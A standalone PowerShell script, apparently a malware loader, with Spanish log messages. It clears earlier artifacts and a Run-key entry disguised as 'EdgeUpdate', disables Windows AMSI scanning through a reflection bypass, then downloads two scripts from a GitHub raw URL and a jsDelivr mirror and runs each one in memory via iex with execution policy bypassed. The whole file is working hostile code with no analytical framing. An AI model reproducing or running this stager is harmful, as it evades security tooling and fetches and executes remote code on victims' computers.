$ErrorActionPreference='Continue';$ProgressPreference='SilentlyContinue'
$LOG="$env:TEMP\run.log"
function L($m){"$(Get-Date -f HH:mm:ss) $m"|Add-Content $LOG; Write-Host $m}
"=== $(Get-Date -f s) pid=$PID ==="|Add-Content $LOG
$E="$env:LOCALAPPDATA\Microsoft\EdgeUpdate"
Get-CimInstance Win32_Process -Filter "Name='powershell.exe'"|?{$_.CommandLine -match 'b\.txt'}|%{Stop-Process -Id $_.ProcessId -Force -EA 0}
Remove-Item "$E\b.txt","$E\upd.vbs","$E\.o" -Force -EA 0
Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' -EA 0
L 'limpieza ok'
$D="$env:TEMP\r"; New-Item -ItemType Directory -Force $D|Out-Null
$B="`$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');`$a.GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true);"
$M=@('https://raw.githubusercontent.com/leorik13-booba/static/main','https://cdn.jsdelivr.net/gh/leorik13-booba/static@main')
function F($n){
  foreach($m in $M){for($i=0;$i -lt 2;$i++){
    try{$r=iwr "$m/$n" -UseBasicParsing -TimeoutSec 20 -Headers @{'User-Agent'='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
      if($r.StatusCode -eq 200 -and $r.Content.Length -gt 200 -and $r.Content -notmatch '<html'){
        L "ok $n len=$($r.Content.Length)";return $r.Content}
      L "descartado $n status=$($r.StatusCode) len=$($r.Content.Length)"}
    catch{L "err $n :: $_"}
    Start-Sleep -Milliseconds 800}}
  L "FALLO $n"
}
foreach($n in 'checkon.ps1','updater.ps1'){
  $c=F $n; if(-not $c){continue}
  $p="$D\$($n -replace '\.ps1$','.txt')"
  $c|Set-Content $p -Encoding UTF8
  $arg="-nop -ep b -noexit -c `"$B iex (gc '$p' -Raw)`""
  L "lanzando $n len_cmd=$($arg.Length)"
  Start-Process powershell -ArgumentList $arg
  Start-Sleep -Milliseconds 1500}
L 'fin'
